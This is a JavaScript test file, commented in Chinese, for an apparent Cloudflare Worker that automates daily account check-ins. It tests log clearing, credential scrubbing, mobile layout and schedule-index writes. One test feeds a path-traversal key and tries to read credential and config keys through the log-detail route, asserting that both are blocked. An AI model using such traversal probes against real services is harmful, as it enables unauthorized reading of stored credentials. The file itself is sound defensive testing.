// 要用 stubUpstream 挂上路由，否则 trackedFetch 的白名单会先拒掉。
const HOST_FIX = "fixture.example.com";
// 真花 n 笔外部请求的步骤
const httpStep = (id, n, label) => ({
  id, label: label || id, cost: n,
  async run(ctx) {
    for (let i = 0; i < n; i += 1) await ctx.fetch(`https://${HOST_FIX}/${id}/${i}`, {});
    return { status: "claimed", message: `${id} 发了 ${n} 次` };
  },
});
const httpTool = (steps, creds) => ({
  ...syntheticTool("fix", steps),
  hosts: [HOST_FIX],
  creds: creds || credsFull,
});
const logKeys = (kv) => [...kv.store.keys()].filter((k) => k.startsWith("v1:run:") || k.startsWith("v1:tick:"));
// 日志的可见面 = 正文 + metadata（列表页只读 metadata，正文没写全也不代表干净）
const everyLogText = (kv) => logKeys(kv).map((k) => `${k}\n${kv.store.get(k)}\n${JSON.stringify(kv.metas.get(k) || {})}`).join("\n");

test("[一轮只留账号日志，不再写整轮汇总", async () => {
  const kv = fakeKv();
  seedFull(kv, "LOGA1");
  await tickWith(kv, [leakyTool(okStep())]);
  const runs = [...kv.store.keys()].filter((k) => k.startsWith("v1:run:"));
  const ticks = [...kv.store.keys()].filter((k) => k.startsWith("v1:tick:"));
  assert.equal(runs.length, 1, `账号日志应有 1 条，实际 ${runs.join(", ")}`);
  assert.equal(ticks.length, 0, `整轮汇总不该再写，实际 ${ticks.join(", ")}`);
  assert.ok(runs[0].includes("LOGA1"));
});

test("[全空转的轮什么都不写", async () => {
  const kv = fakeKv();
  // 配置齐全但一个账号都没有 → 整轮 skipped（「无到期账号」），什么都没跑
  seedConfig(kv);
  const { summary } = await tickWith(kv, [leakyTool(okStep())]);
  const ticks = [...kv.store.keys()].filter((k) => k.startsWith("v1:tick:"));
  assert.equal(ticks.length, 0, `空轮不该写汇总日志，实际 ${ticks.join(", ")}`);
  assert.equal(summary.ran, 0);
  // 空轮也不该有别的残留：调度索引、进度、心跳都不动 —— 无事发生就零写入
  assert.equal(logKeys(kv).length, 0);
});

// 清空日志：范围只限被点的那一个工具，且不能靠 GET 触发
// 用真实注册表里的 qoder —— 路由只认注册表，夹具的 "fix" 会被 404 挡掉

// 窄屏适配：390px 宽的手机上导航会折成两行（「总览」被拆成「总/览」）、
// 表格 640px 撑破屏幕（时间/对象/结果三列全在屏外）。
// 这条守住两件事：窄屏媒体查询存在，且表格每格都带 data-label（卡片式排版的字段名来源）。
test("窄屏适配：导航不折行、表格卡片化所需的 data-label 齐全", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  // 手工造一条 qoder 日志：tickWith 传入的合成工具会顶掉整个注册表，造不出 qoder 的记录
  kv.store.set("v1:run:qoder:0000000000123:qdr-m1", "{}");
  const page = await hit(`/runs?pwd=${PASSWORD}`, { env });
  const css = page.text.match(/<style>([\s\S]*?)<\/style>/)[1];

  // 导航：窄屏下必须禁止折行（折行就是「总览」被拆成两字的原因）
  const navBlock = css.match(/@media \(max-width:720px\)\{[^]*?\.nav\{([^}]*)\}/);
  assert.ok(navBlock, "缺窄屏导航规则");
  assert.match(navBlock[1], /flex-wrap:nowrap/, "窄屏导航必须 nowrap，否则「总览」会被折断");
  assert.match(navBlock[1], /overflow-x:auto/, "窄屏导航要能横向滚，5 项在 360px 放不下");

  // 表格：卡片式排版依赖 td[data-label] 生成字段名，缺一个就少一个字段名
  assert.match(css, /table\.t\{min-width:0;display:block\}/, "窄屏表格没改成块级（仍在横向溢出）");
  assert.match(css, /table\.t thead\{display:none\}/, "窄屏没隐藏表头");
  assert.match(css, /content:attr\(data-label\)/, "缺 data-label 字段名生成规则");

  // 每个数据格都要有 data-label（最后一个操作列允许为空串，它有专门规则隐藏）。
  // 只在 <tbody> 片段里找：CSS 注释里写着 "<td>" 字面量，全页扫会把它当成一个缺属性的格。
  const tbody = page.text.match(/<tbody>([\s\S]*?)<\/tbody>/)[1];
  const tds = [...tbody.matchAll(/<td([^>]*)>/g)].map((m) => m[1]);
  assert.equal(tds.length, 7, `列表页每行应是 7 格，实际 ${tds.length}`);
  const missing = tds.filter((attrs) => !/data-label="/.test(attrs));
  assert.equal(missing.length, 0, `有 ${missing.length} 个 <td> 缺 data-label：${JSON.stringify(missing)}`);
  // 操作列是空串而不是缺属性 —— 两者在 CSS 里待遇不同（空串有 content:none 规则）
  assert.match(tds[tds.length - 1], /data-label=""/, "最后一格（操作列）应带空 data-label");
});

test("清空日志只删被点的那个工具，别家与账号凭据原样留着", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  // 直接造日志，不跑 tick：tickWith 传入的合成工具会顶掉整个注册表，
  // 那样造不出"两个工具各有日志"的前提，而那正是这条测试要守的不变量。
  seedQoder(kv, "qdr-clear");
  seedFull(kv, "LOGA1");
  kv.store.set("v1:run:qoder:0000000000123:qdr-clear", "{}");
  kv.store.set("v1:run:trae:0000000000456:u1", "{}");
  const before = [...kv.store.keys()].filter((k) => k.startsWith("v1:acct:")).sort();
  assert.equal(logKeys(kv).length, 2, `前置：两条日志，实际 ${logKeys(kv).join(", ")}`);

  // GET 只该读，不该写。确认页要显示"当前一页能看到 N 条"，所以一次 list 是免不了的 ——
  // 守的是"没有一次 delete / put"，不是"一个子请求都不花"。
  const before2 = kv.calls.length;
  const page = await hit(`/runs/qoder/clear?pwd=${PASSWORD}`, { env });
  assert.equal(page.status, 200, `确认页打不开：${page.text.slice(0, 200)}`);
  assert.ok(page.text.includes("确认清空"), "确认页没有实际的删除按钮");
  assert.equal(kv.calls.slice(before2).filter((op) => op === "delete" || op === "put").length, 0,
    `GET 打开确认页却动了写操作：${kv.calls.slice(before2).join(",")}`);

  // POST 才真删
  const done = await hit(`/runs/qoder/clear?pwd=${PASSWORD}`, { method: "POST", body: form({ pwd: PASSWORD }), env });
  assert.equal(done.status, 303, `删除没走重定向：${done.status}`);
  assert.match(done.headers.get("location") || "", /cleared=1&traces=0&more=0/, `回执没带真实数字：${done.headers.get("location")}`);

  assert.equal([...kv.store.keys()].filter((k) => k.startsWith("v1:run:qoder:")).length, 0, "被点的工具日志没删干净");
  assert.ok(kv.store.has("v1:run:trae:0000000000456:u1"), "别家工具的日志被误删");
  assert.deepEqual([...kv.store.keys()].filter((k) => k.startsWith("v1:acct:")).sort(), before, "账号记录被误删");

  // 回执页必须把真实数字说出来。判据是 cleared 参数存在（不是 done=cleared）——
  // 写成后者的话这个分支永远进不去，界面上的回执就成了死代码。
  const back = await hit(`/runs?tool=qoder&cleared=1&traces=0&more=0&pwd=${PASSWORD}`, { env });
  assert.ok(back.text.includes("已删除 1 条运行日志、0 份请求记录"), `回执没显示真实数字：${back.text.match(/已删除[^<]*/)}`);
});

test("清空日志删不完时的回执要催你再点一次，不许显示成已清空", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const res = await hit(`/runs?tool=qoder&cleared=28&more=1&pwd=${PASSWORD}`, { env });
  assert.ok(res.text.includes("再点一次"), `删不完却没提示继续：${res.text.match(/已删除[^<]*/)}`);
  assert.ok(!res.text.includes("已删除 28 条运行日志。"), "删不完却显示成已清空");
});

test("清空日志 more=0 时不提示上限（已确认删完），more=1 时才提示再点一次", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  // more=0：clearRunLog 删完后会再 list 一次确认没有剩余，所以文案不该提示"再点一次"
  const done = await hit(`/runs?tool=qoder&cleared=28&traces=0&more=0&pwd=${PASSWORD}`, { env });
  assert.ok(done.text.includes("已删除 28 条运行日志、0 份请求记录。"), "more=0 文案不对");
  assert.ok(!done.text.includes("再点一次"), "more=0 不该提示再点一次");
  assert.ok(!done.text.includes("单次上限"), "more=0 不该提示上限");
  // more=1：预算用完了但库里还有，必须提示再点一次
  const more = await hit(`/runs?tool=qoder&cleared=6&traces=22&more=1&pwd=${PASSWORD}`, { env });
  assert.match(more.text, /已删除 6 条运行日志、22 份请求记录（单次最多 28 条/, "more=1 该提示上限");
  assert.ok(more.text.includes("再点一次"), "more=1 该提示再点一次");
});

test("清空日志的删除范围由注册表把关：未注册的工具 id 到不了 KV", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  kv.store.set("v1:run:evil:0000000000123:u1", "{}");
  const res = await hit(`/runs/evil/clear?pwd=${PASSWORD}`, { method: "POST", body: form({ pwd: PASSWORD }), env });
  assert.equal(res.status, 404, `未注册的工具 id 应该 404，实际 ${res.status}`);
  assert.ok(kv.store.has("v1:run:evil:0000000000123:u1"), "未注册前缀的键被删了");
});

test("清空日志在 KV 最终一致性下不重复计数：delete 后 list 仍返回已删键时只数一次", async () => {
  // 模拟真实 Cloudflare KV：delete 是最终一致性的，之后立即 list 可能还看到已删的键。
  // 这个 kv 在 delete 后的前 3 次 list 里仍返回该键，第 4 次才消失。
  const store = new Map();
  const pending = new Set();   // 已调 delete 但还没传播的键
  let listCount = 0;
  const kv = {
    async get(k) { return store.get(k) ?? null; },
    async put(k, v) { store.set(k, v); },
    async delete(k) { pending.add(k); },
    async list({ prefix, limit }) {
      listCount += 1;
      // 前 3 次 list：pending 里的键仍返回（模拟未传播）；第 4 次起：真正删掉
      const ghost = listCount <= 3;
      const keys = [...store.keys()]
        .filter((k) => k.startsWith(prefix) && (ghost || !pending.has(k)))
        .sort()
        .slice(0, limit)
        .map((name) => ({ name, metadata: null }));
      return { keys, list_complete: true, cursor: "" };
    },
  };
  store.set("v1:run:qoder:8209000000000:u1", "{}");
  const env = envFor(kv);
  const res = await hit(`/runs/qoder/clear?pwd=${PASSWORD}`, { method: "POST", body: form({ pwd: PASSWORD }), env });
  const q = new URL(`https://x${res.headers.get("location")}`).searchParams;
  assert.equal(Number(q.get("cleared")), 1, `KV 最终一致性下应只数 1 条，实际报 ${q.get("cleared")}`);
  assert.equal(q.get("more"), "0", "实际只有 1 条且已删，more 应为 0");
});

test("清空日志删不完时必须说清还剩多少，不许谎报已清空", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  // 60 条日志 > CLEAR_BUDGET(28)：一次删不完，必须报 more
  for (let i = 0; i < 60; i += 1) {
    kv.store.set(`v1:run:qoder:${String(9000000000000 - i).padStart(13, "0")}:u${i}`, "{}");
  }
  const res = await hit(`/runs/qoder/clear?pwd=${PASSWORD}`, { method: "POST", body: form({ pwd: PASSWORD }), env });
  assert.equal(res.status, 303);
  const q = new URL(`https://x${res.headers.get("location")}`).searchParams;
  assert.equal(Number(q.get("cleared")), 28, `一次最多删 CLEAR_BUDGET 条，实际报 ${q.get("cleared")}`);
  assert.equal(q.get("more"), "1", "删不完却没报 more —— 界面会说「已清空」而库里还剩 32 条");
  assert.equal([...kv.store.keys()].filter((k) => k.startsWith("v1:run:qoder:")).length, 32, "剩下的应原样留着");
});

test("清空日志的按钮只在筛选到具体工具时出现，「全部」页不给危险操作", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const all = await hit(`/runs?pwd=${PASSWORD}`, { env });
  assert.ok(!all.text.includes("清空日志"), "「全部」页不该出现清空按钮：那里没有「一个工具」可清，做成清空全库会误伤所有记录");
  const one = await hit(`/runs?tool=qoder&pwd=${PASSWORD}`, { env });
  assert.ok(one.text.includes("清空日志"), "筛选到具体工具时该有清空入口");
  assert.ok(one.text.includes("/runs/qoder/clear"), "清空入口的地址不对");
});

test("[运行日志带 30 天 TTL", async () => {
  const kv = fakeKv();
  seedFull(kv, "LOGA2");
    const ttls = [];
  const wrapped = {
    ...kv,
    async put(key, value, options) {
      if (key.startsWith("v1:run:")) ttls.push(options && options.expirationTtl);
      return kv.put(key, value, options);
    },
  };
  const budget = makeBudget(45);
  await runTick({ env: { ...envFor(kv), CHECKIN_KV: wrapped }, budget, tools: [leakyTool(okStep())], trigger: "manual", now: cst(10) });
  assert.equal(ttls.length, 1, "账号日志该带 TTL");
  assert.ok(ttls.every((t) => t === 30 * 86400), `TTL 应为 30 天，实际 ${ttls.join(", ")}`);
});

fixtureTest("[列表页零次 get，且摘要文本确实来自 metadata", async () => {
  const kv = fakeKv();
  seedFull(kv, "LOGB1");
  await tickWith(kv, [leakyTool(okStep("唯一摘要标记-7F3A", 7))]);
  kv.calls.length = 0;
  const res = await authed("/runs", envFor(kv));
  assert.equal(res.status, 200);
  assert.equal(kv.calls.filter((c) => c === "get").length, 0, "列表页一次正文都不该读，摘要全在 metadata 里");
  // 这条才是"摘要进 metadata"设计的真守卫：没读正文，页面上却出现了正文里才有的摘要。
  // shim 早先不存 metadata，这条链路整个没被执行过，测试照样绿。
  assert.ok(res.text.includes("唯一摘要标记-7F3A"), "列表页没渲染出 metadata 里的摘要");
  assert.ok(res.text.includes("+7"));
});

test("[详情页展示步骤与预算", async () => {
  const kv = fakeKv();
  seedFull(kv, "LOGB2");
  await tickWith(kv, [leakyTool(okStep())]);
  const key = [...kv.store.keys()].find((k) => k.startsWith("v1:run:") && k.includes("LOGB2"));
  const res = await authed(`/runs/${encodeURIComponent(key)}`, envFor(kv));
  assert.equal(res.status, 200);
  // 断言要盯住表格单元：.b-claimed 这类 CSS 名在每一页的 <style> 里都有，只 includes("claim") 会假通过
  assert.ok(res.text.includes(">claim</td>"), "应列出步骤");
  // 详情页把「外部请求」与「KV」分成两个读数：各走各的额度，
  // 混在一个「子请求」里会让人以为 KV 也在那 50 里面。
  assert.ok(res.text.includes("本账号外部请求"), "应显示这一条记录自己花掉的外部请求");
  // 账本已收敛成一本（只记外部 HTTP），KV 不再计数，所以不该有 KV 那一行
  assert.ok(!res.text.includes("本次调用 KV"), "详情页不该再有 KV 次数（账本已不记它）");
  // 笼统的「子请求」标签不许留着：那个口径已经不存在
  assert.ok(!/>子请求</.test(res.text), "不该再出现笼统的「子请求」标签");
});

test("[键名不合法或指向别的命名空间时返回未找到页，不是 500", async () => {
  const kv = fakeKv();
  seedFull(kv, "LOGC0");
  const env = envFor(kv);
  assert.equal((await authed("/runs/%2e%2e%2fsecret", env)).status, 200);
  assert.equal((await authed("/runs/nope:whatever", env)).status, 200);
  // 借详情路由去读凭据键 / 调度索引 / 配置键：读不到，也不能把内容渲出来
  for (const foreign of ["v1:acct:fix:LOGC0", "v1:schedidx:fix", "v1:tool:fix"]) {
    const res = await authed(`/runs/${encodeURIComponent(foreign)}`, env);
    assert.equal(res.status, 200, `${foreign} 应走未找到页`);
    assert.ok(!res.text.includes(SECRET_VALUE), `${foreign} 的内容被渲到页面上了`);
    assert.equal(await readRunLog(env, foreign), null, `${foreign} 通过了 readRunLog 的白名单`);
  }
});

test("[凭据不进日志：原文、5 位短码、URL 编码与 base64 形态、label 全覆盖", async () => {
  const kv = fakeKv();
  seedFull(kv, "LOGC1");
  await tickWith(kv, [leakyTool([leakStep()])]);
  const blob = everyLogText(kv);
  for (const form of [SECRET_VALUE, PIN, encodeURIComponent(SECRET_VALUE), encodeURIComponent(PIN), btoa(SECRET_VALUE), btoa(PIN)]) {
    assert.ok(!blob.includes(form), `日志里出现了凭据形态 ${form.slice(0, 14)}…`);
  }
  assert.ok(blob.includes("••••"), "被洗掉的位置要留下打码符，否则分不清是没泄漏还是压根没写入");
});

fixtureTest("[凭据的四个出口：响应 HTML、/api/tick、cron 的 console.log、落盘日志", async () => {
  const savedSteps = FIX.steps;
  FIX.steps = [leakStep()];
  const kv = fakeKv();
  const env = envFor(kv);
  try {
    seedFull(kv, "EXIT1");
    const html = await hit(`/account/fix/EXIT1/run?pwd=${PASSWORD}`, { method: "POST", body: form({ pwd: PASSWORD }), env });
    assert.equal(html.status, 200);
    assert.ok(!html.text.includes(SECRET_VALUE), "手动执行的响应 HTML 里有凭据原文");
    assert.ok(!html.text.includes(PIN), "手动执行的响应 HTML 里有短验证码原文");

    seedFull(kv, "EXIT2");
    const api = await authed("/api/tick", env);
    assert.ok(!api.text.includes(SECRET_VALUE), "/api/tick 响应里有凭据原文");
    assert.ok(!api.text.includes(PIN), "/api/tick 响应里有短验证码原文");

    seedFull(kv, "EXIT3");
    const logs = [];
    const orig = console.log;
    console.log = (...a) => logs.push(a.join(" "));
    try {
      await worker.scheduled({ cron: "*/30 * * * *", scheduledTime: cst(11) * 1000 }, env);
    } finally {
      console.log = orig;
    }
    assert.ok(logs.some((l) => l.includes("[checkin] {")), "cron 该输出结构化汇总");
    // Workers Logs 会长期留存并可 Logpush 导出，比 KV 更容易外流
    assert.ok(!logs.join("\n").includes(SECRET_VALUE), "cron 的 console.log 里有凭据原文");
    assert.ok(!everyLogText(kv).includes(SECRET_VALUE), "落盘日志里有凭据原文");
  } finally {
    FIX.steps = savedSteps;
  }
});

test("[非敏感的枚举值不能被当秘密洗：plan=pro 要原样留在摘要里", async () => {
  const kv = fakeKv();
  seedFull(kv, "ENUM1");
  await tickWith(kv, [leakyTool([{
    id: "claim", label: "领取", cost: 4,
    async run() { return { status: "error", message: "套餐 pro 的进程进度 3/4" }; },
  }])]);
  const key = [...kv.store.keys()].find((k) => k.startsWith("v1:run:"));
  // 旧的按长度反向替换会把枚举值 pro 从 "process" 这类正常文案里挖掉；
  // 现在只洗声明了 secret 的字段，枚举值不参与，所以这句必须完整
  assert.ok(kv.store.get(key).includes("套餐 pro 的进程进度"), "枚举值被当成凭据反向替换了");
});

test("[熵门槛：被误标 secret 的短枚举值不洗，5 位短信码照洗", async () => {
  // 这条修的是 §6.4 那个"给第 5 个工具埋的坑"：`secret` 由字段声明说了算，
  // 而工具作者会误把枚举值标成 secret（套餐档位、模式开关）。
  // 没有门槛时值 "pro" 会让 message 里每次出现 pro 都变成 8 个黑点。
  //
  // 反方向同样重要：WorkBuddy 的短信验证码是 5 位纯数字，按"长度门槛"过滤会整类漏掉。
  // 早先的版本正是靠长度过滤，5 位码整个漏出去过。所以门槛必须看"有没有信息量"，
  // 不能只看长度。
  const short = scrubSecrets("套餐 pro 已升级，status=ok，HTTP 401，重试 1 次", ["pro", "ok", "1", "free"]);
  assert.equal(short, "套餐 pro 已升级，status=ok，HTTP 401，重试 1 次",
    "短枚举值不该被洗成黑点：诊断文案被毁掉比泄漏一个枚举值严重得多");

  // 5 位纯数字：长度够、含数字，两条低熵判据都不命中 → 必须照洗
  const pin = scrubSecrets("验证码 44321 提交失败", ["44321"]);
  assert.ok(!pin.includes("44321"), `5 位短信码必须洗掉：${pin}`);
  assert.match(pin, /提交失败/, "洗掉之后其余文案要留着");

  // 短但含数字的组合（长度 4，含数字）也照洗 —— 它不是自然语言里的枚举词
  assert.ok(!scrubSecrets("工单 A1b2 已处理", ["A1b2"]).includes("A1b2"), "含数字的短码不该放过");

  // 真凭据永远照洗，无论形态
  for (const real of ["eyJhbGciOiJIUzI1NiJ9.SUPERSECRETVALUE.doNotLeak", "rt-wb-old-XXXXXXXX", "0123456789abcdef"]) {
    assert.ok(!scrubSecrets(`上游回显 ${real} 结束`, [real]).includes(real), `真凭据必须洗掉：${real}`);
  }
  // 长纯字母也不是枚举（"abcdefgh" 这种），仍要洗
  assert.ok(!scrubSecrets("上游回了 abcdefgh 结束", ["abcdefgh"]).includes("abcdefgh"),
    "长纯字母仍具信息量，不该被当枚举放过");

  // URL 编码 / base64 形态也要过门槛：低熵值即使变形也一并放过
  assert.equal(scrubSecrets("free", ["free"]), "free");
});

test("[含长 base64 路径的合法回调 URL 不该被兜底正则整段吃掉", async () => {
  const kv = fakeKv();
  seedFull(kv, "URL1");
  const url = "https://api.oem.com/callback/abcdefghijklmnopqrstuvwxyz0123456789/status";
  await tickWith(kv, [leakyTool([{
    id: "claim", label: "领取", cost: 4,
    async run() { return { status: "error", message: `回调地址 ${url} 已登记` }; },
  }])]);
  const blob = everyLogText(kv);
  // 排查「回调没生效」恰恰需要看这段路径，泛化的长 base64 正则把它洗成了 ••••
  assert.ok(blob.includes("/callback/"), "回调地址中段被洗掉了");
  assert.ok(blob.includes("/status"), "回调地址尾段被洗掉了");
});

test("[一步没做的轮次报「今日已领」，且不重复计积分", async () => {
  assert.equal(aggregate([{ status: "claimed", reused: true }, { status: "ok", reused: true }]), "already",
    "全部复用进度的一轮不该报成功领取 —— 上游一个请求都没收到");
  const kv = fakeKv();
  seedFull(kv, "REU1");
  // 造一个 stale 进度（clearProgress 写失败留下的）：单步工具、这一步今天已经 claimed
  kv.store.set("v1:step:fix:REU1", JSON.stringify({
    day: logicalDay(0, cst(10)), done: { claim: { status: "claimed", message: "ok", credits: 50 } }, order: ["claim"],
  }));
  const { summary } = await tickWith(kv, [leakyTool([{ id: "claim", label: "领取", cost: 4, async run() { return { status: "claimed", message: "又领了一次", credits: 50 }; } }])]);
  const view = summary.plan[0].accounts[0];
  assert.equal(view.status, "already", "复用轮报了成功领取，用户会以为这一轮真领到了东西");
  assert.equal(view.credits, 0, "复用来的积分不该再算一遍");
});

fixtureTest("[「执行」跳过到期判定立刻跑，但仍受预算约束", async () => {
  const kv = fakeKv();
  seedFull(kv, "MANUAL1");
  const tool = leakyTool(okStep());
  const budget = makeBudget(45);
  await runTick({ env: { ...envFor(kv) }, budget, tools: [tool], trigger: "manual", now: cst(10) });
  assert.equal(JSON.parse(kv.store.get("v1:schedidx:fix")).entries.MANUAL1.lastStatus, "claimed");
  kv.calls.length = 0;
  const res = await hit("/account/fix/MANUAL1/run", { method: "POST", body: form({ pwd: PASSWORD }), env: envFor(kv) });
  assert.equal(res.status, 200);
  assert.ok(res.text.includes("MANUAL1"));
  assert.ok(kv.count > 0, "手动执行应当真的动了 KV");
});

fixtureTest("[工具配置未完成时「执行」被拒绝，不拿残缺配置打上游", async () => {
  const kv = fakeKv();
  seedFull(kv, "CFG1");
  kv.store.delete("v1:tool:fix");          // 配置整个没填
  const tool = leakyTool([]);
  tool.config = [{ key: "endpoint", label: "接入点", required: true }];
  tool.steps = [{ id: "claim", label: "领取", cost: 4, async run() { throw new Error("不该被执行"); } }];
  const callsBefore = kv.count;
  const view = await runAccountNow({ env: envFor(kv), budget: makeBudget(45), tool, uid: "CFG1", trigger: "manual", now: cst(10) });
  assert.equal(view.status, "error");
  assert.match(view.message, /工具配置未完成/, "要如实说是被配置闸挡住的");
  assert.match(view.message, /接入点/, "要说出缺哪一项");
  // 拒绝路径只该读一次停用标记 + 一次配置，不该逐账号读（KV 走自己的额度，
  // 但"读多少"仍是要守的不变量 —— 多读就是线性成本）
  assert.ok(kv.count - callsBefore <= 2, `拒绝路径只该花一次读 + 一次停用标记，实际 ${kv.count - callsBefore} 次`);
  assert.ok(!kv.store.has("v1:step:fix:CFG1"), "被拒绝的执行不该留下进度");
  const page = await hit("/account/fix/CFG1/run", { method: "POST", body: form({ pwd: PASSWORD }), env: envFor(kv) });
  assert.ok(page.text.includes("工具配置未完成"), "页面上要看得出的原因");
});

fixtureTest("[「测试」按钮只在工具实现了 validate 时出现", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  seedFull(kv, "VALA1");
  const withValidate = await authed("/tool/fix", env);
  assert.match(withValidate.text, /name="pwd"[^>]*>\s*<button[^>]*type="submit"[^>]*>测试/);

  const original = FIX.validate;
  delete FIX.validate;
  try {
    const without = await authed("/tool/fix", env);
    assert.ok(!/>\s*测试\s*</.test(without.text), "工具没实现 validate，按钮不该出现");
  } finally {
    FIX.validate = original;
  }
});

fixtureTest("[手动测试不写状态、不写日志、不新建索引", async () => {
  const kv = fakeKv();
  seedFull(kv, "VALB1");
  const res = await hit("/account/fix/VALB1/validate", { method: "POST", body: form({ pwd: PASSWORD }), env: envFor(kv) });
  assert.equal(res.status, 200);
  assert.ok(res.text.includes("会话票据格式有效"));
  assert.equal(logKeys(kv).length, 0, "测试不该写运行日志");
  assert.ok(!kv.store.has("v1:schedidx:fix"), "测试连调度索引都不该新建");
});

test("[测试的响应 HTML 也不含凭据原文", async () => {
  const savedValidate = FIX.validate;
  FIX.validate = async (ctx) => ({ status: "error", message: `票据 ${JSON.stringify(ctx.account.cred)} 被拒` });
  const kv = fakeKv();
  seedFull(kv, "VALC1");
  try {
    const res = await hit("/account/fix/VALC1/validate", { method: "POST", body: form({ pwd: PASSWORD }), env: envFor(kv) });
    assert.ok(!res.text.includes(SECRET_VALUE), "validate 的响应把凭据回显出来了");
    assert.ok(!res.text.includes(PIN), "validate 的响应把短验证码回显出来了");
  } finally {
    FIX.validate = savedValidate;
  }
});

fixtureTest("[需要处理的账号会在工具页顶部出现红条，损坏记录也算", async () => {
  const kv = fakeKv();
  seedFull(kv, "STUCK1");
  kv.store.set("v1:acct:fix:BRK9", "{not json");
  await tickWith(kv, [leakyTool([{ id: "a", label: "甲", cost: 4, async run() { return { status: "login_required", message: "401" }; } }])]);
  const page = await authed("/tool/fix", envFor(kv));
  assert.ok(page.text.includes("需要你处理"), "缺红条");
  assert.ok(page.text.includes("STUCK1"));
  // 损坏记录进不了调度索引，而红条是从索引算的 —— 它必须靠账号列表补上
  assert.ok(/需要你处理[\s\S]{0,200}BRK9/.test(page.text), "红条漏了损坏记录");
});

fixtureTest("[日志列表与总览流显示备注名，不是 uid", async () => {
  const kv = fakeKv();
  seedFull(kv, "LBL01");
  await tickWith(kv, [leakyTool(okStep())]);
  const env = envFor(kv);
  // 写侧：meta.label 记的是记录那一刻的备注名
  const run = (await listRunLog(env, { limit: 20, toolIds: ["fix"] })).find((r) => r.kind === "run");
  assert.equal(run.meta.label, "备注-LBL01", "运行日志 metadata 里该有备注名");
  // 读侧：列表页对象列、总览流都优先显示备注名；uid 仍留在详情页正文里可查
  const list = await authed("/runs", env);
  assert.ok(list.text.includes("fix/备注-LBL01"), "列表页对象列该显示备注名");
  assert.ok(!list.text.includes("fix/LBL01"), "列表页不该再以 tool/uid 形态显示（uid 出现在详情链接里是正常的）");
  const home = await authed("/", env);
  assert.ok(home.text.includes("fix/备注-LBL01"), "总览流该显示备注名");
  const detail = await authed(`/runs/${encodeURIComponent(run.key)}`, env);
  assert.ok(detail.text.includes("备注-LBL01"), "详情页标题该显示备注名");
});

fixtureTest("[损坏记录要在 /runs 里露头", async () => {
  const kv = fakeKv();
  seedFull(kv, "BRKOK");
  kv.store.set("v1:acct:fix:BRKX", "{not json");
  await tickWith(kv, [leakyTool(okStep())]);
  const runs = await listRunLog(envFor(kv), { limit: 20, toolIds: ["fix"] });
  assert.ok(runs.some((r) => r.key.includes("BRKX")), "损坏记录没写账号日志，它在观测层是隐形的");
  const page = await authed("/runs", envFor(kv));
  assert.ok(page.text.includes("BRKX"), "日志列表页搜不到损坏记录");
  // 但不许因此把假状态固化进索引
  const idx = JSON.parse(kv.store.get("v1:schedidx:fix") || '{"entries":{}}');
  assert.equal(idx.entries.BRKX, undefined, "坏记录不该被写进调度索引");
});

fixtureTest("[工具页成本有上界：60 个账号不撞 50 硬顶，并如实说明截断", async () => {
  const kv = fakeKv();
  kv.store.set("v1:tool:fix", JSON.stringify({ portal: "cn", timeoutSec: "15" }));
  for (let i = 0; i < 60; i += 1) {
    kv.store.set(`v1:acct:fix:SEAT${i}`, JSON.stringify({
      label: `座${i}`, cred: { seatId: `SEAT${i}`, plan: "pro", session: SECRET_VALUE }, createdAt: 1, updatedAt: 1,
    }));
  }
  const res = await authed("/tool/fix", envFor(kv));
  assert.equal(res.status, 200, `60 个账号时工具页 500 了（子请求 ${kv.count} 次）`);
  assert.ok(kv.count < 50, `工具页用了 ${kv.count} 次子请求`);
  assert.match(res.text, /只列出前 20 个/, "截断了要说明");
  assert.match(res.text, /共 60 个账号/, "总数要说实话，好让人知道少了多少");
});

test("[索引写回只覆盖自己改过的那几位", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  seedFull(kv, "PARA1");
  seedFull(kv, "PARA2");
  const stale = await loadSchedIndex(env, "fix");          // A 轮次开始时读的快照
  await runAccountNow({
    env: { ...env }, budget: makeBudget(45),
    tool: leakyTool(okStep()), uid: "PARA2", now: cst(10),
  });                                                        // B 在 A 运行期间写完并落了条目
  stale.entries.PARA1 = { ...schedOf(stale.entries.PARA1), lastStatus: "claimed", lastStatusDate: logicalDay(0, cst(10)) };
  await commitSchedEntries(env, "fix", { PARA1: stale.entries.PARA1 });
  const entries = JSON.parse(kv.store.get("v1:schedidx:fix")).entries;
  // 整份覆盖的话：A 那份 stale 快照一写，B 刚落的条目就没了
  assert.deepEqual(Object.keys(entries).sort(), ["PARA1", "PARA2"], "只提交自己那几位，别人的更新必须留着");
  assert.equal(entries.PARA2.lastStatus, "claimed");
});

fixtureTest("[首页有最近运行流", async () => {
  const kv = fakeKv();
  seedFull(kv, "FEED1");
  await tickWith(kv, [leakyTool(okStep())]);
  const home = await authed("/", envFor(kv));
  assert.ok(home.text.includes("最近运行"));
  assert.ok(home.text.includes("FEED1"));
});

// 总览的运行流与进度条必须有显式布局规则：否则 <a> 保持行内元素，
// 多条记录连成一行；而 <i> 是空元素，没有显式宽高就是 0×0，
// 卡片上的账号进度条会什么都不剩。
test("总览的运行流与进度条有布局规则：<a> 必须显式 flex，色块必须显式宽高", async () => {
  const kv = fakeKv();
  seedFull(kv, "FLOW1");
  await tickWith(kv, [leakyTool(okStep())]);
  const page = await authed("/", envFor(kv));
  const css = page.text.match(/<style>([\s\S]*?)<\/style>/)[1];

  // 运行流的每一行：<a class="flowitem"> 里挨着放 who / 徽章 / 摘要 / 时间。
  // 不写 display:flex 就还是行内元素，多条记录会连成一段。
  assert.match(css, /\.flowitem\{[^}]*display:flex/, "运行流没显式 flex，多条记录会连成一行");
  // .who 固定宽 + 省略号：不给固定宽，每行的摘要起点都不一样，时间戳也就参差不齐
  assert.match(css, /\.flowitem \.who\{[^}]*width:96px/, "运行流的账号列没有固定宽，时间戳会参差不齐");
  assert.match(css, /\.flowitem \.m\{[^}]*flex:1/, "摘要列不吃掉剩余空间，右边的时间戳会被顶走");
  // 首行不该有分隔线（:first-child 命中的是第一条记录，不是容器）
  assert.match(css, /\.flowitem:first-child\{[^}]*border-top:0/, "运行流首行不该有分隔线");

  // 进度条：<i> 是空元素，必须有显式宽高，否则 0×0
